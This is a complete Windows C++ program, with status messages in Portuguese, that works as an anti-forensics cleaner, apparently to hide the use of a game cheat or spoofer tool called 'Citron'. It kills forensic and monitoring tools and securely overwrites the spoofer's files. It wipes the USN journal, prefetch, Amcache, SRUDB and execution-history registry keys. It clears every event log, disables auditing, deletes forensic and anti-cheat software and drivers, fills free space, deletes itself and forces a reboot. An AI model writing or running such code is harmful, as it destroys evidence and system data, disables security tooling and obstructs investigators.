#define _CRT_SECURE_NO_WARNINGS
#define NOMINMAX
#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <shellapi.h>
#include <shlobj.h>
#include <winevt.h>
#include <winioctl.h>
#include <tlhelp32.h>
#include <shlwapi.h>
#include <winreg.h>

#include <vector>
#include <string>
#include <thread>
#include <atomic>
#include <chrono>
#include <random>
#include <filesystem>
#include <cstdio>
#include <cstring>
#include <cstdint>
#include <algorithm>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "wevtapi.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "user32.lib")

namespace fs = std::filesystem;

static std::atomic<bool> g_stop{false};
static std::wstring g_exeDir;

static bool IsAdmin() {
    BOOL ret = FALSE;
    SID_IDENTIFIER_AUTHORITY ntAuth = SECURITY_NT_AUTHORITY;
    PSID adminGroup = nullptr;
    if (AllocateAndInitializeSid(&ntAuth, 2, SECURITY_BUILTIN_DOMAIN_RID,
            DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &adminGroup)) {
        CheckTokenMembership(nullptr, adminGroup, &ret);
        FreeSid(adminGroup);
    }
    return ret != FALSE;
}

static void RunHidden(const wchar_t* cmd, DWORD timeoutMs) {
    STARTUPINFOW si{}; si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};
    std::wstring c = cmd;
    if (CreateProcessW(nullptr, c.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW,
            nullptr, nullptr, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, timeoutMs);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

static void KillProcessByName(const wchar_t* name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, name) == 0) {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (h) { TerminateProcess(h, 1); CloseHandle(h); }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

static void KillPythonForScript() {
    RunHidden(L"wmic process where \"name='pythonw.exe' and commandline like '%downloads_win_fcf%'\" call terminate", 5000);
    RunHidden(L"wmic process where \"name='python.exe' and commandline like '%downloads_win_fcf%'\" call terminate", 5000);
    RunHidden(L"wmic process where \"name='pythonw.exe' and commandline like '%citron%'\" call terminate", 5000);
    RunHidden(L"wmic process where \"name='python.exe' and commandline like '%citron%'\" call terminate", 5000);
}

static bool TryDeleteFile(const std::wstring& path) {
    SetFileAttributesW(path.c_str(), FILE_ATTRIBUTE_NORMAL);
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h != INVALID_HANDLE_VALUE) {
        LARGE_INTEGER size{};
        if (GetFileSizeEx(h, &size) && size.QuadPart > 0) {
            const DWORD CHUNK = 65536;
            std::vector<BYTE> buf(CHUNK);
            std::mt19937_64 rng((uint64_t)GetTickCount64() ^ (uint64_t)(uintptr_t)&buf);
            LONGLONG rem = size.QuadPart;
            while (rem > 0) {
                DWORD toWrite = (DWORD)((rem < CHUNK) ? rem : CHUNK);
                for (DWORD i = 0; i < toWrite; i += 8) {
                    uint64_t v = rng();
                    DWORD n = (toWrite - i >= 8) ? 8 : (toWrite - i);
                    memcpy(buf.data() + i, &v, n);
                }
                DWORD written = 0;
                if (!WriteFile(h, buf.data(), toWrite, &written, nullptr)) break;
                rem -= written;
            }
            FlushFileBuffers(h);
        }
        CloseHandle(h);
    }
    if (DeleteFileW(path.c_str())) return true;
    if (MoveFileExW(path.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT)) return true;
    return false;
}

static void ClearPrefetch() {
    WIN32_FIND_DATAW fd{};
    HANDLE h = FindFirstFileW(L"C:\\Windows\\Prefetch\\*.pf", &fd);
    if (h != INVALID_HANDLE_VALUE) {
        do {
            std::wstring p = L"C:\\Windows\\Prefetch\\";
            p += fd.cFileName;
            SetFileAttributesW(p.c_str(), FILE_ATTRIBUTE_NORMAL);
            DeleteFileW(p.c_str());
        } while (FindNextFileW(h, &fd));
        FindClose(h);
    }
}

static void DeleteUsnJournal(const wchar_t* driveLetter) {
    std::wstring vol = L"\\\\.\\";
    vol += driveLetter;
    vol += L":";
    HANDLE h = CreateFileW(vol.c_str(), GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (h != INVALID_HANDLE_VALUE) {
        USN_JOURNAL_DATA_V0 q{};
        DWORD bytes = 0;
        if (DeviceIoControl(h, FSCTL_QUERY_USN_JOURNAL, nullptr, 0, &q, sizeof(q), &bytes, nullptr)) {
            DELETE_USN_JOURNAL_DATA dj{};
            dj.UsnJournalID = q.UsnJournalID;
            dj.DeleteFlags = USN_DELETE_FLAG_DELETE;
            DeviceIoControl(h, FSCTL_DELETE_USN_JOURNAL, &dj, sizeof(dj), nullptr, 0, &bytes, nullptr);
        }
        CloseHandle(h);
    }
    std::wstring cmd = L"fsutil usn deletejournal /d ";
    cmd += driveLetter;
    cmd += L":";
    RunHidden(cmd.c_str(), 15000);
}

static void StopService(const wchar_t* name) {
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) return;
    SC_HANDLE svc = OpenServiceW(scm, name, SERVICE_STOP | SERVICE_QUERY_STATUS);
    if (svc) {
        SERVICE_STATUS ss{};
        ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
}

static void StartService(const wchar_t* name) {
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) return;
    SC_HANDLE svc = OpenServiceW(scm, name, SERVICE_START);
    if (svc) { StartServiceW(svc, 0, nullptr); CloseServiceHandle(svc); }
    CloseServiceHandle(scm);
}

static void ClearEventLogsParallel() {
    EVT_HANDLE enumH = EvtOpenChannelEnum(nullptr, 0);
    if (!enumH) return;
    std::vector<std::wstring> channels;
    DWORD bufSize = 512, used = 0;
    std::vector<wchar_t> buf(bufSize);
    while (true) {
        BOOL ok = EvtNextChannelPath(enumH, bufSize, buf.data(), &used);
        if (ok) channels.emplace_back(buf.data());
        else {
            DWORD err = GetLastError();
            if (err == ERROR_INSUFFICIENT_BUFFER) { bufSize = used + 64; buf.resize(bufSize); continue; }
            break;
        }
    }
    EvtClose(enumH);
    int nThreads = (int)std::min<unsigned>(8, std::max<unsigned>(1, std::thread::hardware_concurrency()));
    std::atomic<size_t> idx{0};
    std::vector<std::thread> threads;
    for (int t = 0; t < nThreads; ++t)
        threads.emplace_back([&]() {
            while (!g_stop.load()) {
                size_t i = idx.fetch_add(1);
                if (i >= channels.size()) break;
                EvtClearLog(nullptr, channels[i].c_str(), nullptr, 0);
            }
        });
    for (auto& t : threads) t.join();
}

static void FastFill(int seconds) {
    wchar_t tempPath[MAX_PATH]{};
    GetTempPathW(MAX_PATH, tempPath);
    std::wstring tempDir(tempPath);
    ULARGE_INTEGER freeBytes{};
    GetDiskFreeSpaceExW(tempDir.c_str(), &freeBytes, nullptr, nullptr);
    int nThreads = (int)std::min<unsigned>(8, std::max<unsigned>(1, std::thread::hardware_concurrency()));
    LONGLONG totalFree = (LONGLONG)(freeBytes.QuadPart * 8 / 10);
    LONGLONG perThread = totalFree / nThreads;
    if (perThread <= 0) return;
    g_stop.store(false);
    std::atomic<int> active{nThreads};
    std::vector<std::thread> threads;
    for (int i = 0; i < nThreads; ++i) {
        threads.emplace_back([&, i]() {
            std::wstring fname = tempDir + L"fill" + std::to_wstring(i) + L".bin";
            HANDLE h = CreateFileW(fname.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                FILE_ATTRIBUTE_TEMPORARY | FILE_FLAG_SEQUENTIAL_SCAN, nullptr);
            if (h == INVALID_HANDLE_VALUE) { active--; return; }
            const DWORD CHUNK = 1024 * 1024;
            std::vector<BYTE> buf(CHUNK);
            std::mt19937_64 rng((uint64_t)GetTickCount64() ^ (uint64_t)i);
            for (DWORD j = 0; j < CHUNK; j += 8) {
                uint64_t v = rng();
                DWORD n = (CHUNK - j >= 8) ? 8 : (CHUNK - j);
                memcpy(buf.data() + j, &v, n);
            }
            LONGLONG rem = perThread;
            while (!g_stop.load() && rem > 0) {
                DWORD written = 0;
                if (!WriteFile(h, buf.data(), CHUNK, &written, nullptr)) break;
                rem -= written;
            }
            CloseHandle(h);
            DeleteFileW(fname.c_str());
            active--;
        });
    }
    auto start = std::chrono::steady_clock::now();
    while (active.load() > 0) {
        if (std::chrono::steady_clock::now() - start >= std::chrono::seconds(seconds)) {
            g_stop.store(true);
            break;
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(200));
    }
    g_stop.store(true);
    for (auto& t : threads) t.join();
}

static void DisableAuditing() {
    RunHidden(L"auditpol.exe /set /category:* /success:disable /failure:disable", 15000);
}

static bool EnableShutdownPrivilege() {
    HANDLE hToken = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken))
        return false;
    LUID luid{};
    if (!LookupPrivilegeValueW(nullptr, L"SeShutdownPrivilege", &luid)) {
        CloseHandle(hToken);
        return false;
    }
    TOKEN_PRIVILEGES tp{};
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    BOOL ok = AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), nullptr, nullptr);
    CloseHandle(hToken);
    return ok != FALSE && GetLastError() == ERROR_SUCCESS;
}

static void DeleteDir(const std::wstring& path) {
    std::error_code ec;
    fs::remove_all(path, ec);
}

static void DeleteGlobInDir(const std::wstring& dir, const wchar_t* pattern) {
    WIN32_FIND_DATAW fd{};
    std::wstring full = dir + pattern;
    HANDLE h = FindFirstFileW(full.c_str(), &fd);
    if (h != INVALID_HANDLE_VALUE) {
        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            std::wstring p = dir + fd.cFileName;
            SetFileAttributesW(p.c_str(), FILE_ATTRIBUTE_NORMAL);
            DeleteFileW(p.c_str());
        } while (FindNextFileW(h, &fd));
        FindClose(h);
    }
}

static void KillAllTargets() {
    const wchar_t* killList[] = {
        L"CitronSpoofer.exe", L"CitronV2.exe", L"CitronLite.exe",
        L"FTKImager.exe", L"FTKImagerLite.exe", L"EnCase.exe", L"Autopsy64.exe", L"Autopsy.exe",
        L"volatility.exe", L"vol.exe", L"DumpIt.exe", L"winpmem.exe", L"MagnetRAMCapture.exe",
        L"Belkasoft.exe", L"X-WaysForensics.exe", L"WinHex.exe", L"ProcessHacker.exe",
        L"procexp64.exe", L"procexp.exe", L"SystemInformer.exe", L"Autoruns64.exe", L"autoruns.exe",
        L"TCPView.exe", L"Wireshark.exe", L"tshark.exe", L"dumpcap.exe", L"Fiddler.exe",
        L"mitmproxy.exe", L"HxD.exe", L"010Editor.exe", L"regshot.exe", L"RegScanner.exe"
    };
    for (auto* k : killList) KillProcessByName(k);
    KillPythonForScript();
}

static void RemoveTargetsEverywhere() {
    const wchar_t* targets[] = {
        L"CitronSpoofer.exe", L"CitronV2.exe", L"CitronLite.exe", L"downloads_win_fcf.pyw"
    };

    std::vector<std::wstring> roots;
    if (!g_exeDir.empty()) roots.push_back(g_exeDir);
    wchar_t cwd[MAX_PATH]{};
    if (GetCurrentDirectoryW(MAX_PATH, cwd)) roots.push_back(std::wstring(cwd) + L"\\");

    wchar_t profile[MAX_PATH]{};
    if (SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile) == S_OK) {
        std::wstring p = profile;
        roots.push_back(p + L"\\Desktop\\");
        roots.push_back(p + L"\\Downloads\\");
        roots.push_back(p + L"\\Documents\\");
        roots.push_back(p + L"\\Imagens\\");
        roots.push_back(p + L"\\Pictures\\");
        roots.push_back(p);
    }

    int removed = 0;
    for (auto* t : targets) {
        bool done = false;
        for (auto& r : roots) {
            std::wstring direct = r + L"\\" + t;
            if (GetFileAttributesW(direct.c_str()) != INVALID_FILE_ATTRIBUTES) {
                for (int attempt = 0; attempt < 3 && !done; ++attempt) {
                    if (TryDeleteFile(direct)) {
                        fwprintf(stdout, L"[OK] Removido: %s\n", direct.c_str());
                        removed++;
                        done = true;
                    } else {
                        Sleep(400);
                    }
                }
            }
            if (done) break;
        }
        if (done) continue;

        for (auto& r : roots) {
            std::error_code ec;
            if (!fs::exists(r, ec)) continue;
            for (fs::recursive_directory_iterator it(r, fs::directory_options::skip_permission_denied, ec), end;
                 it != end && !ec; it.increment(ec)) {
                if (_wcsicmp(it->path().filename().c_str(), t) == 0) {
                    std::wstring p = it->path().wstring();
                    for (int attempt = 0; attempt < 3; ++attempt) {
                        if (TryDeleteFile(p)) {
                            fwprintf(stdout, L"[OK] Removido: %s\n", p.c_str());
                            removed++;
                            done = true;
                            break;
                        }
                        Sleep(400);
                    }
                    if (done) break;
                }
            }
            if (done) break;
        }
    }
    fwprintf(stdout, L"[OK] Arquivos removidos: %d/4\n", removed);
}

int wmain(int argc, wchar_t** argv) {
    if (!IsAdmin()) {
        fwprintf(stderr, L"[!] Precisa rodar como Administrador.\n");
        return 1;
    }

    bool noReboot = false;
    for (int i = 1; i < argc; ++i)
        if (wcscmp(argv[i], L"--no-reboot") == 0) noReboot = true;

    {
        wchar_t self[MAX_PATH]{};
        if (GetModuleFileNameW(nullptr, self, MAX_PATH)) {
            g_exeDir = self;
            auto pos = g_exeDir.find_last_of(L"\\/");
            if (pos != std::wstring::npos) g_exeDir = g_exeDir.substr(0, pos + 1);
        }
    }

    fwprintf(stdout, L"[*] Limpeza Forense Total - sem cipher - auto reboot\n\n");

    KillAllTargets();
    fwprintf(stdout, L"[OK] Processos encerrados\n");

    RemoveTargetsEverywhere();

    DeleteUsnJournal(L"C");
    ClearPrefetch();

    RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU");
    RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\Classes\\Local Settings\\Software\\Microsoft\\Windows\\Shell\\MuiCache");
    RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\UserAssist");
    RegDeleteTreeW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Session Manager\\AppCompatCache");
    RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\ComDlg32\\OpenSavePidlMRU");
    RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\ComDlg32\\LastVisitedPidlMRU");
    RegDeleteTreeW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Services\\bam\\State\\UserSettings");
    RegDeleteTreeW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Services\\dam\\State\\UserSettings");

    RunHidden(L"ipconfig.exe /flushdns", 10000);
    SHEmptyRecycleBinW(nullptr, nullptr, SHERB_NOCONFIRMATION | SHERB_NOPROGRESSUI | SHERB_NOSOUND);

    StopService(L"DPS");
    DeleteFileW(L"C:\\Windows\\System32\\SRU\\SRUDB.dat");
    StartService(L"DPS");

    DeleteGlobInDir(L"C:\\Windows\\AppCompat\\Programs\\", L"Amcache.hve*");
    DeleteGlobInDir(L"C:\\ProgramData\\Microsoft\\Search\\Data\\Applications\\Windows\\", L"Windows.edb");
    DeleteGlobInDir(L"C:\\ProgramData\\Microsoft\\Search\\Data\\Applications\\Windows\\", L"*.log");

    DeleteDir(L"C:\\ProgramData\\Microsoft\\Windows\\WER\\ReportArchive");
    DeleteDir(L"C:\\ProgramData\\Microsoft\\Windows\\WER\\ReportQueue");
    DeleteDir(L"C:\\ProgramData\\Microsoft\\RAC\\PublishedData");
    DeleteDir(L"C:\\ProgramData\\Microsoft\\RAC\\StateData");

    {
        wchar_t local[MAX_PATH]{};
        SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, local);
        std::wstring base = std::wstring(local) + L"\\ConnectedDevicesPlatform\\";
        std::error_code ec;
        if (fs::exists(base, ec)) {
            for (auto& entry : fs::directory_iterator(base, ec)) {
                if (entry.is_directory(ec)) {
                    DeleteGlobInDir(entry.path().wstring() + L"\\", L"ActivitiesCache.db*");
                }
            }
        }
    }

    {
        wchar_t app[MAX_PATH]{};
        SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0, app);
        DeleteFileW((std::wstring(app) + L"\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt").c_str());
    }

    DeleteGlobInDir(L"C:\\Windows\\System32\\LogFiles\\WMI\\", L"*.etl");
    DeleteGlobInDir(L"C:\\Windows\\System32\\LogFiles\\Firewall\\", L"*.log");
    DeleteGlobInDir(L"C:\\ProgramData\\Microsoft\\Windows\\WDI\\", L"*.etl");
    DeleteGlobInDir(L"C:\\Windows\\System32\\Tasks\\", L"*Citron*");

    const wchar_t* dirsToKill[] = {
        L"C:\\FTK", L"C:\\EnCase", L"C:\\Autopsy",
        L"C:\\Program Files\\Autopsy", L"C:\\Program Files\\AccessData",
        L"C:\\Program Files\\Guidance Software", L"C:\\Program Files\\Magnet Forensics",
        L"C:\\Program Files\\Belkasoft", L"C:\\Program Files\\X-Ways",
        L"C:\\Program Files\\Wireshark", L"C:\\ProgramData\\FTK", L"C:\\ProgramData\\EnCase",
        L"C:\\ProgramData\\Autopsy", L"C:\\ProgramData\\AccessData",
        L"C:\\ProgramData\\Magnet Forensics", L"C:\\ProgramData\\Belkasoft",
        L"C:\\ProgramData\\Wireshark", L"C:\\ProgramData\\EasyAntiCheat",
        L"C:\\ProgramData\\Riot Games\\Vanguard", L"C:\\Program Files (x86)\\EasyAntiCheat",
        L"C:\\Program Files\\Riot Vanguard", L"C:\\ProgramData\\BattlEye"
    };
    for (auto* d : dirsToKill) DeleteDir(d);

    DeleteGlobInDir(L"C:\\Windows\\System32\\drivers\\", L"EasyAntiCheat*.sys");
    DeleteGlobInDir(L"C:\\Windows\\System32\\drivers\\", L"vgk*.sys");
    DeleteGlobInDir(L"C:\\Windows\\System32\\drivers\\", L"BEDaisy.sys");

    {
        wchar_t tmp[MAX_PATH]{};
        GetTempPathW(MAX_PATH, tmp);
        std::wstring tempDir(tmp);
        for (auto* pat : { L"*forensic*", L"*FTK*", L"*EnCase*", L"*Autopsy*", L"*Volatility*", L"*Magnet*" })
            DeleteGlobInDir(tempDir, pat);
    }
    fwprintf(stdout, L"[OK] Artefatos forenses removidos\n");

    ClearEventLogsParallel();
    DisableAuditing();
    fwprintf(stdout, L"[OK] Event logs limpos\n");

    fwprintf(stdout, L"[*] Preenchendo espaco livre (45s)...\n");
    FastFill(45);
    fwprintf(stdout, L"[OK] Fast fill concluido\n");

    {
        wchar_t self[MAX_PATH]{};
        GetModuleFileNameW(nullptr, self, MAX_PATH);
        MoveFileExW(self, nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
    }

    if (!noReboot) {
        fwprintf(stdout, L"[*] Reiniciando em 5 segundos...\n");
        EnableShutdownPrivilege();
        ExitWindowsEx(EWX_REBOOT | EWX_FORCEIFHUNG, 0);
    } else {
        fwprintf(stdout, L"[*] --no-reboot: encerrando sem reiniciar.\n");
    }
    return 0;
}
